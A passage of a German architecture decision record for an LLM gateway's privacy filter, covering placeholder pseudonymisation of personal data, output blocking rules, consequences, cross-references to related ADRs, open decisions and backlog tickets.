| N-2 | Zeichenfolgen mit fremdem Typnamen aus der Anfrage, die das Modell in der Antwort wiederholt | (a) `[UNBEKANNT]` wie in D1; (b) erhalten, wenn sie unverändert an den Anbieter gesendet wurden, also keinen Treffer enthielten; sie werden nicht Teil von `K`, ihr Inhalt wird in der Antwort weiter geprüft | (b) im Folge-ADR: Vorlagen mit eigenen nummerierten Platzhaltern wie `[KUNDE_1]` behalten ihre Form, wie es der Wortlaut von R-17-02 und R-17-06 vorsah, und die Lücke bleibt geschlossen, weil der Inhalt in Anfrage und Antwort geprüft wird. Aufwand: eine weitere request-lokale Menge aus dem gesendeten Text (nur Zeichenfolgen, keine Zuordnung, wie `E`), die nur R-17-07 auswertet. Tests: `[ANHANG_2]` aus der Anfrage bleibt in der Antwort erhalten; `[KUNDE_2]`, das nur in der Antwort steht, wird `[UNBEKANNT]`; ein Treffer innerhalb einer erhaltenen Zeichenfolge wird nach R-17-09 behandelt. Bis zum Entscheid gilt (a). | Chefarchitekt/PO mit dem Folge-ADR (N-1) |
| N-3 | Hervorhebung und Zählung von Platzhaltern in der Web-Oberfläche | (a) Muster in `PlaceholderText.tsx` auf `[REDACTED]`, `[UNBEKANNT]` und Typnamen aus `PLACEHOLDER_LABEL` beschränken; (b) unverändert lassen | (a) in UI-01 mit der Liste der Typnamen aus API-01: Die Vorschau hebt `[ANHANG_2]` dann nicht mehr hervor und zählt die Zeichenfolge nicht als ersetzt. Die Grenze aus W4 für eingehende Platzhalter wie `[PERSON_1]` bleibt bis zum Entscheid zu OP-17-02. | UX/Frontend-Architekt in UI-01 |
| N-4 | Zählwerte `placeholders_unknown` und `placeholders_inbound` | nach OP-3 in [ADR-019](ADR-019-beobachtbarkeit-ohne-rohtext.md) (zu W5 dort): (a) zwei Metrikzähler ohne Mandant; (b) Audit-Felder mit Schema-Version 2 | (a) wie in ADR-019 OP-3. ADR-019 empfiehlt (a) schon für D1, D1 hat aber keine Metriken (ADR-023 AB-10: «keine Telemetrie»). In D1 zählt nur der Kern Ersetzungen nach R-17-07 in `OutputCheckResult.placeholders_unknown`; die Data Plane gibt den Wert weder in der Antwort noch in Audit oder Log weiter, und `placeholders_inbound` zählt D1 nicht. Umsetzung mit dem Metrikkatalog nach D1; `placeholders_inbound` zählt eingehende Platzhalter nach der engeren Regel. | Chefarchitekt/PO mit ADR-019 OP-3 |

## Konsequenzen

**Positiv:** Ein Regelwerk für Eingabe und Antwort, eine Policy-Version, kein zusätzlicher Zustand. Platzhalter sind innerhalb eines Requests eindeutig. Kein Originalwert kann durch die Antwortverarbeitung in die Antwort gelangen.

**Negativ und Restrisiken:**

- Die Erkennung ist nicht lückenlos; ein neuer, nicht erkannter Wert erreicht den Client (§04 Grenzen).
- Im Mehrrunden-Chat wechseln Nummern (R-17-03). Das Modell sieht `[PERSON_1]` im Verlauf und `[PERSON_2]` für dieselbe Person; Antworten können uneinheitlich wirken.
- Antworten mit Musterdaten der BLOCK-Klassen (Beispiel `CC-REQ-06`: Lohnausweis mit Beispiel-AHV) werden verworfen. Eine erfundene AHV-Nummer mit gültiger Prüfziffer ist von einer echten nicht unterscheidbar.
- Übersetzung in eine nicht unterstützte Sprache (zum Beispiel Italienisch im MVP) sperrt die Antwort nach dem Versand (R-17-13; abhängig von ADR-016).
- Fehlblockaden nach Versand sind teurer als vor Versand.

**Auswirkungen auf Sicherheit und Datenschutz:**

1. Kein Mapping über das Request-Ende hinaus; `K` und die Zuordnung werden nicht serialisiert, nicht geloggt, nicht in Fehler-, Audit- oder Trace-Objekte kopiert.
2. Fehlerantworten, Logs, Traces und Audit enthalten keine Rohwerte, keine Treffertexte, keine Platzhalter-Zeichenfolgen und keine Teile der verworfenen Antwort, nur Zählwerte (INV-14, INV-15).
3. Eine gesperrte Antwort wird sofort verworfen; kein Zwischenspeicher, keine Quarantäne.
4. Der Anbieter hat die transformierte Anfrage bereits erhalten; das ist im Audit mit `provider_dispatched` sichtbar und nicht rückholbar (§03 Fail closed).

**Betriebs- und Kostenfolgen:**

1. Jede Sperre in Schritt 7 verwirft einen bereits abgerechneten Anbieteraufruf. `usage` bleibt intern für Audit und Nutzungszahlen erhalten (`kanonisches-anfrage-und-antwortmodell.md` Abschnitt 5, Regel 3); die Kosten erscheinen in der Nutzungsübersicht, obwohl der Client nichts erhält.
2. Wiederholt der Client nach einer Sperre, entsteht ein zweiter abgerechneter Aufruf (Fehlerkatalog R5). `X-Should-Retry: false` und der Fehlertext raten davon ab.
3. Die Antwortprüfung verdoppelt die Klassifikationslast je Anfrage (GAP-LAI-13). L11 hat ein eigenes Zeitbudget und Vorrang in der Warteschlange (`architekturvalidierung.md`, Budget L11 15 s, Vorschlag).
4. Kennzahl für den Betrieb: Anteil der Sperren in Stufe `output` je Route; Anstieg ist ein Alarmgrund (Kosten, Modellverhalten). Zahlen zu Kosten im internen Dokument, nicht im Repo.
5. Demo D1: Der Demo-Anbieter ohne Netzwerk verursacht keine Kosten; die Regeln gelten unverändert.

**Folgearbeiten:** Grammatik im API-Vertrag festschreiben; `[UNBEKANNT]` in Grammatikdokumentation und UI-Texten aufnehmen; Fixtures nach Validierung; Korrekturen aus dem Abschnitt «Widersprüche».

## Verträglichkeit mit anderen ADR

| ADR | Berührung | Verträglich, weil |
|---|---|---|
| ADR-016 Sprachen | Sprache der Antwort | ANNAHME: ADR-016 behandelt die Antwort wie die Eingabe (DE/EN/FR, IT als Ausbau). Nicht unterstützte Sprache am Ausgang → R-17-13. Weicht ADR-016 ab, ist R-17-13 anzupassen. |
| ADR-018 Mehranbieter-Routing | Adapter und Fehlerklassen | Der Filter arbeitet auf dem anbieterneutralen `CanonicalResponse`; Toolcalls erkennt jeder Adapter (P-12). Keine Sperre löst einen Wechsel von Anbieter, Modell oder Region aus. |
| ADR-019 Beobachtbarkeit | Metadaten | Der Filter liefert nur Zählwerte: `output.decision`, `output.category_counts`, `placeholders_unknown`, `placeholders_inbound`, `stage`, `reason`, `provider_dispatched`. Diese Felder müssen in die Allowlist; keine Platzhalter-Zeichenfolgen, keine Texte. |
| ADR-020 Testarchitektur | Fake-Provider, Kanarien | Der Fake-Provider braucht skriptbare Antworten für alle Regeln R-17-06 bis R-17-13; Kanarien-Lecktests prüfen Antwort, Fehler und Logs. T04 und T13 sind Merge-Schranke für PRIV-03 und UI-01. |

## Widersprüche zu vorhandenen Konzeptdokumenten

| Nr. | Dokument, Stelle | Widerspruch | Auflösung durch diesen ADR |
|---|---|---|---|
| W1 | `docs/design/api/examples/chat-completions-responses.json`, `CC-RES-04`; `chat-completions.md` OP-CC-01 | Beispiel unterstellt, dass die Person aus dem Verlauf wieder `[PERSON_1]` erhält und die neue Person `[PERSON_2]`. Nach R-17-02 sind es `[PERSON_2]` und `[PERSON_3]`. | Beispieltext und Notiz anpassen; Zählung `PERSON: 2` bleibt. |
| W2 | `docs/architecture/architekturvalidierung.md` F21 | «Resultat ungültig» des Output-Filters → 503. | Inhaltlich nicht analysierbar → 403 `NOT_ANALYZABLE` (wie API-ABW-24 am Eingang); nur technischer Ausfall → 503. |
| W3 | `architekturvalidierung.md` F22 | Code `OUTPUT_BLOCKED (V)` | Kein Code aus Master §06; es gilt 403 `POLICY_BLOCKED` mit `stage: output` (wie `api-vertrag.md` 6.5). |
| W4 | `docs/security/sicherheitsinvarianten.md` INV-42; `komponente-text-vergleich.md` Annahme A2 | Eingehende platzhalterähnliche Zeichenfolgen würden umgeschrieben, sodass sie der Grammatik nicht mehr entsprechen. | Änderungsvorschlag: Neutralisierung eingehender Platzhalter durch Reservierung der Nummer (R-17-02); Umschreiben nur für erfundene Platzhalter in der Antwort (R-17-07). Folge für die Vorschau: Ein eingehender Platzhalter wird dort als «Ersetzt» hervorgehoben (OP-17-02). |
| W5 | `CC-RES-06` | Kurztext «Antwort gemäss Organisationsrichtlinie gesperrt.» | Katalogtext aus ÄV-FK-02 (R-17-14). |
| W6 | `docs/requirements/gap-analyse-entwurf-b.md` GAP-B21 | Empfiehlt «nur markieren» für PERSON/CONTACT. | Verworfen (Option E), weil T04 und §04 die Durchsetzung verlangen. |
| W7 | `docs/ux/ux-konzept.md` 4.5, Text `chat.placeholders` | Sagt nichts zu Nummernwechseln zwischen Nachrichten. | Ergänzung vorgeschlagen: «In einer neuen Nachricht kann dieselbe Angabe eine andere Nummer erhalten.» |

## Quellen

1. Master-Spezifikation v0.2, Kapitel 01 bis 12 (Projektquelle).
2. Interne Konzeptdokumente im Repository, wie im Text mit Pfad genannt; abgerufen am 15.12.2026.

Aussagen über Drittprodukte enthält dieser ADR nicht.

## Offene Punkte und Entscheidungen für den Auftraggeber

| Nr. | Entscheid | Optionen | Empfehlung |
|---|---|---|---|
| OP-17-01 | Restrisiko neuer Namen und Kontaktdaten in Antworten | (a) redigieren (dieser ADR); (b) je Profil Webchat «nur markieren», API «redigieren» | (a) für MVP und Demo D1; (b) erst nach Messung der Fehlblockaden und mit Entscheid des Owners, da Abweichung von T04 |
| OP-17-02 | Kennzeichnung eingehender Platzhalter in Vorschau und Antwort | (a) keine; (b) Zählwert `placeholders_inbound` im Objekt `privacy`, Hinweis in der Oberfläche | (b), Entscheid im Review des API-Vertrags |
| OP-17-03 | Kanonisierung veränderter Platzhalter (`[Person_1]` → `[PERSON_1]`) | (a) nie; (b) nach Messung der Modellausgaben | (b), Messung im Spike mit synthetischen Fixtures |
| OP-17-04 | Zeitpunkt für R2 (reversible Pseudonymisierung) | (a) nach MVP-Pilot; (b) nie | (a) nur mit eigenem ADR, verschlüsseltem kurzlebigem Vault, Actor-/Session-Bindung, eigener Bedrohungsanalyse und DSFA-Screening |
| OP-17-05 | Schwelle für Neubeurteilung (Anteil gesperrter legitimer Antworten) | Wert nach Goldset-Messung | offen bis Messung; kein Wert vor Messung |

## Auswirkungen auf das Backlog

| Ticket | Inhalt | Abhängigkeit | Fertig, wenn |
|---|---|---|---|
| PRIV-03 | Output-Filter nach R-17-05 bis R-17-16 | PRIV-02, ROUTE-01 | T04, Fail-closed-Fixtures und Negativfälle grün |
| PRIV-02 | Platzhaltervergabe mit Reservierung (R-17-01 bis R-17-04) | POL-01 | Mehrrunden-Fixture `CC-REQ-04` liefert `[PERSON_2]`, `[PERSON_3]` |
| API-01 | Grammatik, `[UNBEKANNT]`, Katalogtext ÄV-FK-02, Korrektur `CC-RES-04`, `CC-RES-06` | – | Vertrag und Beispiele konsistent |
| UI-01 | escapeter Text, Platzhalter-Hervorhebung, Text `chat.placeholders` ergänzt | API-01 | T13 und T-UX-07 grün |
| QA-01 | Fake-Provider-Skripte und Kanarien für Antwortpfad (ADR-020) | PRIV-03 | Merge-Schranke aktiv |
| SEC (Dokument) | INV-42 nach W4 anpassen | Freigabe am Phasentor | Invariante und ADR stimmen überein |
